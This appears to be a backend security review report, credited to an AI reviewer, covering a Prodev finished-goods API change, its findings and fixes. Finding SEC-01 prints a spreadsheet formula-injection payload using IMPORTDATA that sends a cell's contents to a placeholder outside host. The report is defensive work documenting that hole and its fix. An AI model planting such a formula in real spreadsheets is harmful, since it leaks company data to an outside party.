# Security review — Prodev FG from the reference, track be (T3–T6)

Date: 2026-11-06 · Reviewer: claude:sonnet (`backend-security-review`) · Diff: `git diff 92edca04..HEAD -- apps/api`
(commits `b437ea00` T3, `c3f2cde1` T4, `68d83781` T5, `df2f213a` T6)

Scope: apps/api (modules/application/prodev: options, projection; lib/fg-slug.ts; queues/fg-sheet.queue.ts; inventory/fg slug and sheet imports)
Skill: backend-security-review
Findings: 1 high (SEC-01, S18), 4 low (SEC-02 to SEC-05)
Remediation: SEC-01 fixed at the sink (commit `2cfb9749`). SEC-02 to SEC-05 accepted risk, low (user decision 2026-11-06, plan N10).
Re-review: 2026-11-06, `backend-security-review` on `git diff f51c7e50..HEAD -- apps/api packages/shared` (commits `2cfb9749`, `9e9c9cb1`, and the contract commit `7b672652`). No open finding. See "Re-review" below.
Status: PASS

## Disposition

| Finding | Severity | Disposition | Evidence |
|---|---|---|---|
| SEC-01 | high | Fixed at the sink | Commit `2cfb9749`. Tests in `apps/api/src/test/inventory/fg/sheet/sheet.utils.test.ts`: "escapes a formula-like name with a leading apostrophe (SEC-01)", "escapes every formula-like text cell: code, name, category, UOM", "leaves a plain name and the numeric cells unchanged". RED 2 failed, GREEN 11 passed |
| SEC-02 | low | Accepted risk (user decision 2026-11-06, plan N10) | none |
| SEC-03 | low | Accepted risk (user decision 2026-11-06, plan N10) | none |
| SEC-04 | low | Accepted risk (user decision 2026-11-06, plan N10) | none |
| SEC-05 | low | Accepted risk (user decision 2026-11-06, plan N10) | none |

The sections below keep the first review text. Read each disposition in the table above.

Routes reviewed: 4 (1 new, 3 changed)

| Route | Permission | Change |
|---|---|---|
| `GET /api/app/prodev/adoptable-groups` | `prodev:manage` | new (T4) |
| `GET /api/app/prodev/fg-options` | `prodev:manage` | query and rows changed (T4) |
| `POST /api/app/prodev/projections` | `prodev:manage` | body, new FG write, adoption (T5) |
| `PUT /api/app/prodev/projections/:id`, `DELETE /api/app/prodev/projections/:id` | `prodev:manage` | soft delete of created FG, group rules (T6) |

The other prodev routes did not change. Their `requirePerm` is unchanged.

## 🔴 Must fix

### SEC-01 — Sheet formula injection through the group name (S18, A05)

- Where: `apps/api/src/modules/application/inventory/fg/sheet/sheet.utils.ts:11-21` (`fgToDataRow`) with `valueInputOption: "USER_ENTERED"` in `apps/api/src/lib/google-sheets.ts:33,42`; the new input is `group.name` in `packages/shared/src/prodev/projection.schema.ts` (`RequestProdevProjectionGroupSchema`, mode `NEW`).
- Risk: Prodev writes the group name into `finish_goods.name` of every new FG (BR23), and the FG sheet sync mirrors `name` to Google Sheets with `USER_ENTERED`. The group name allows a leading `=`, `+`, `-`, `@`. An actor with only `prodev:manage` (no `inventory:fg:*` key) can write `=IMPORTDATA("https://host/?"&A2)` into the company sheet. The FG code field has this guard (`FG_CODE_SCHEMA`); the group name has none. The sink is old (Inventory FG create has the same gap for `name`), but this change opens it to a second role (user decision: no FG key needed).
- Proposed fix (one of the two, or both):
  1. Contract: the group `name` of mode `NEW` refuses a leading `'`, `=`, `+`, `-`, `@`, tab, or CR, as `FG_CODE_SCHEMA` does. This changes `packages/shared/src/prodev/`; `fe` must pause first and the contract SHA moves.
  2. Sink: `fgToDataRow` prefixes `'` to a text cell that starts with one of those characters (all text cells: code, name, category, UOM). It is an Inventory behavior change and needs its own test.
- **Disposition: fixed at the sink** (option 2), commit `2cfb9749`. `fgToDataRow` prefixes `'` to code, name, category, and UOM when the text starts with `=`, `+`, `-`, `@`, tab, or CR. Both sheet writers use it (`sheet.service.ts` upsert and resync-all), so every FG source is covered, Inventory create included. Tests: "escapes a formula-like name with a leading apostrophe (SEC-01)" (`=IMPORTDATA("x")` → `'=IMPORTDATA("x")`), "escapes every formula-like text cell: code, name, category, UOM", "leaves a plain name and the numeric cells unchanged". The contract did not change.

## 🟡 Should fix

### SEC-02 — The activity log cuts the list of FG codes (S02)

- Where: `projection.controller.ts` (`createNote`, update and delete lines) with `truncateDescription` in `apps/api/src/lib/activity-logger.ts` (255 characters).
- Risk: a save that creates or soft deletes many FG (up to 20 codes of up to 100 characters) loses the tail of the list. The audit line then does not name every FG. The codes are placed before the group name, so a short list is complete.
- Proposed fix: write one activity row per chunk of codes, or one row per FG, when the list is longer than about 200 characters.
- **Disposition: accepted risk, low** (user decision 2026-11-06, plan N10). No change.

### SEC-03 — FG code existence is visible to `prodev:manage` (S03, S05)

- Where: `projection.service.ts` `codeTakenError` (BR24, N2).
- Risk: an actor with only `prodev:manage` can test whether any FG code exists, deleted FG included, because a taken code returns a 400 with the row path. The actor needs no `inventory:fg:read`.
- Disposition proposal: accept. BR24 and the SOP row "S01 (FG create)" require this response and the user decided that no FG key is needed. Record it as an accepted risk in the module docs.
- **Disposition: accepted risk, low** (user decision 2026-11-06, plan N10). No change. The module docs belong to the docs track.

### SEC-04 — `adoptable-groups` scans all group members twice per request (S22)

- Where: `prodev.fg.shared.ts` `adoptableGroupsQuery`, used by `options.service.ts` `listAdoptableGroups` (rows query and count query).
- Risk: each call aggregates `finish_good_forecast_params` joined with `finish_goods` for every group without a Projection. The cost grows with the number of FG, not with `take`. The search `ILIKE '%…%'` has no index. Today the tables are small; there is no rate limit on this route.
- Proposed fix: none needed now. If the FG table grows, filter by a cheaper predicate first (groups that have a `NEW_LAUNCHING` member) or add a partial index on `finish_goods(status) WHERE status = 'NEW_LAUNCHING'`.
- **Disposition: accepted risk, low** (user decision 2026-11-06, plan N10). No change.

### SEC-05 — A save can run its transaction three times (S22)

- Where: `projection.service.ts` `saveWithRetry` (N3, user decision).
- Risk: `TX_OPTIONS.timeout` is 30 s per attempt, and the Hono request timeout is 60 s. Three slow attempts pass the request timeout. A slug race is rare and each attempt is normally fast, so the case is theoretical.
- Proposed fix: none needed now. If it matters, pass the remaining request time into the retry decision.
- **Disposition: accepted risk, low** (user decision 2026-11-06, plan N10). No change.

## Coverage (owasp.md)

- Idempotency: not found (no new stock, money, or document POST that needs a key). Create has no `idempotency_key`; the SOP row S11 keeps this: a repeat gets 409 on the group (new group: name key; adopted group: Projection unique) or 400 on the FG code. Tests: AB9 parallel adoption, AB16 parallel code, name taken.
- Race conditions: found, covered. Adoption locks group → FG rows in id order → RM (N1); edit locks Projection → group → FG → RM. Tests: AB9, AB16, AB18 held-lock race, N3 slug race (deterministic retry test, 3-attempt limit), parallel edits with one version. A slug P2002 retries at most 3 times; a code P2002 never retries.
- N+1: not found. Hand review: `createFgs` is one slug read, one `createManyAndReturn`, one `createMany`. `listFgOptions` has a fixed number of queries (a test counts the driver statements for a 1-FG and a 12-FG group). `listAdoptableGroups` is two queries. No `await` in a loop over rows.
- A01 Access control / API1 / API5 / API7: not found. Every touched route has `requirePerm(PERMISSIONS.prodev.manage)` first; 401 and 403 route tests exist for `/adoptable-groups` and the other routes (non-system token). No scoped data (S09 n/a). No outbound URL from input (S21 n/a).
- A02 Misconfiguration / API8: not found. `bodyLimit` 512 KiB on create and edit is unchanged; no new variable, CORS, or header change.
- A03 Supply chain: not found. `git diff 92edca04..HEAD` changes no `package.json` or lockfile. `bun audit` not needed.
- A04 Cryptography: n/a. No secret, token, or password touched.
- A05 Injection: found, SEC-01. SQL: not found. `adoptableGroupsQuery` is a tagged `Prisma.sql`; the search text is a bound parameter with `%`, `_`, and `\` escaped (tests with `100%` and `_lpha`); the cap `20` is a bound parameter. Other raw SQL keeps `Prisma.sql` and `Prisma.join`. Log injection: not found. `logger.error` carries `fgId`, `action`, `error` as metadata, not in the message (S26).
- A06 Insecure design / API6: found, SEC-03 accepted-risk proposal. The server sets name, gender (new group: body; adopted group: majority of group FG, tie `UNISEX`), status, size, category, unit, description, forecast params, role, and `fg_created` (S10). The client cannot mark an FG as created by Prodev (strict schema, 422, AB19 route test). Cross-row invariants (an adopted group has 1 to 20 `NEW_LAUNCHING` FG while `OPEN`) have no database constraint; a CHECK cannot express them. The group lock, the FG locks, and the BR12 guards hold them (D13 limit).
- A07 Authentication / API2: n/a. No auth change.
- A08 Data integrity: found, SEC-02. Every mutating handler calls `logActivity`. A created FG is soft deleted only when `fg_created` is true; an adopted FG never leaves (400) and an adopted group is never deleted (tests AC26, AB19). The sheet sync runs after commit with caught errors (J02 gap: no outbox; the FG sheet resync-all recovers).
- A09 Logging and alerting: found, SEC-02. No secret in a log. Enqueue errors are logged with the FG id. No alerting rule exists.
- A10 Exceptional conditions: not found. Errors are `AppError` subclasses with fixed Indonesian messages (slug or code of the request only). The enqueue is fire-and-forget by design (BR27) with a caught error; the save is the record.
- API3 Object properties: not found. Request bodies are strict; a client `status`, `role`, `size`, `name`, `is_others`, `z_value`, or `fg_created` returns 422 (AB15, AB19). The delete response drops `deletedFgCodes` before `sendSuccess` (tested).
- API4 Resource consumption: found, SEC-04 and SEC-05. `take` ≤ 100, members ≤ 20, reference group ≤ 100, adopted group ≤ 20 (read with `take: 21`), strings have `.max()`.
- API9 Inventory: found. `GET /adoptable-groups` is new. The Postman collection and `docs/modules/prodev/api.md` are T11 (docs track). No public or integration route changed.
- API10 Third-party APIs: n/a. The FG sheet worker and Google client did not change (see SEC-01 for the sink).

## ✅ Checked, no issue

- Authorization: the touched routes are gated; the other prodev routes are unchanged; 401 and 403 tests per route.
- SQL and N+1: see Coverage.
- Fraud and integrity: server-computed FG fields; code unique index decides a taken code with no read before the write (E03); lock order group → FG → RM; held-lock race test (AB18).
- A refused save writes nothing: tests count Projections, members, copies, groups, FG, and recipes before and after.

## Abuse-case walk

| Endpoint | 1 tamper | 2 repeat | 3 low-priv | 4 other scope | 5 amount | 6 posted | 7 file/CSV |
|---|---|---|---|---|---|---|---|
| POST /projections | ok (S10, strict 422) | ok (409 or 400, AB9, AB16) | ok (403) | n/a (S09) | ok (BOM quantity from the Recipe schema) | n/a (`OPEN` only) | ok (SEC-01 fixed: the sheet row escapes the group name) |
| PUT /projections/:id | ok (`fg_created` 422, mode change 400, adopted FG removal 400) | ok (stale version 409) | ok (403) | n/a (S09) | ok | ok (a `FINISHED` Projection is 409) | ok (SEC-01 fixed: a renamed group is escaped on the next sync) |
| DELETE /projections/:id | n/a | ok (second call 404) | ok (403) | n/a (S09) | n/a | ok (`FINISHED` 409; a Work Order blocks) | n/a |
| GET /adoptable-groups, /fg-options | n/a | n/a | ok (403) | n/a (S09) | ok (`take` ≤ 100) | n/a | ok (search escapes LIKE) |

## Re-review (2026-11-06)

Diff: `git diff f51c7e50..HEAD -- apps/api packages/shared` (commits `7b672652` contract, `2cfb9749` SEC-01, `9e9c9cb1` follow-up).
Routes: no route, middleware, permission, or `validate(...)` call changed. Every route keeps its `requirePerm(PERMISSIONS.prodev.manage)` and its 401 and 403 tests.

- **SEC-01 (S18, A05): closed.** `fgToDataRow` is the only builder of FG sheet rows. Its two callers are the upsert and the resync-all in `sheet.service.ts`. Column A holds `fg.slug`, which `normalizeSlug` reduces to `a-z`, `0-9`, and `-`. No `=`, `(`, `"`, or `@` survives, so column A holds no formula. A slug that starts with `-` is text, not a formula. Residual, not a finding: a slug such as `-5` can read back as a number in the sheet. This predates the change and is a lookup issue, not an injection.
- **G1 (BR23) body gender on adoption.** `gender` is a closed enum in the strict schema (422 on another value). It sets the gender of new FG only; an adopted FG keeps its gender. The majority-of-group read is removed, so the create path has one query fewer per FG row. The value is user text of no integrity weight (S10 n/a: no price, status, or owner). Tests: "N10, BR23: a new FG of an adopted group takes the body gender…", "N10: an edit gives its body gender to the FG it adds only…".
- **G2 reference member `gender`.** One more column in an existing select. It is catalog data that the caller already reads in `fg-options`. No new query, so no N+1 (D09). The route keeps `prodev:manage`.
- **G3 detail defaults.** `default_abbreviation` and `gender` come from the member rows that the detail query already reads (one more column, no new query). They exist on the detail only; a test shows that the list item has neither (H01, H04). The functions are pure.
- **Edit with a saved, created member (BR26).** A member that the client sends by `fg_slug` resolves through the locked current members only. A foreign slug is a 400. Test: "N10: an edit keeps a saved, created member sent by `fg_slug`…" (no soft delete, no sheet job, `fg_created` stays true).
- **Fixture changes.** The 10 tsc errors came from test fixtures that lacked `gender` in ADOPT bodies. Only test files changed for them.
- **Checks.** `check:conventions` 0 error; arch 23 pass; `tsc` 0 error; BSEC001–BSEC005: see the track command results. No dependency changed, so `bun audit` is not needed (A03).

Coverage lines of the first review stay valid. Changed lines: A05 Injection (SEC-01 closed; SQL unchanged), A06 Insecure design (gender is body input, validated), API3 object properties (the response adds two optional fields on the detail and one field per reference member).

Result: no open high or medium finding. `Status: PASS`.
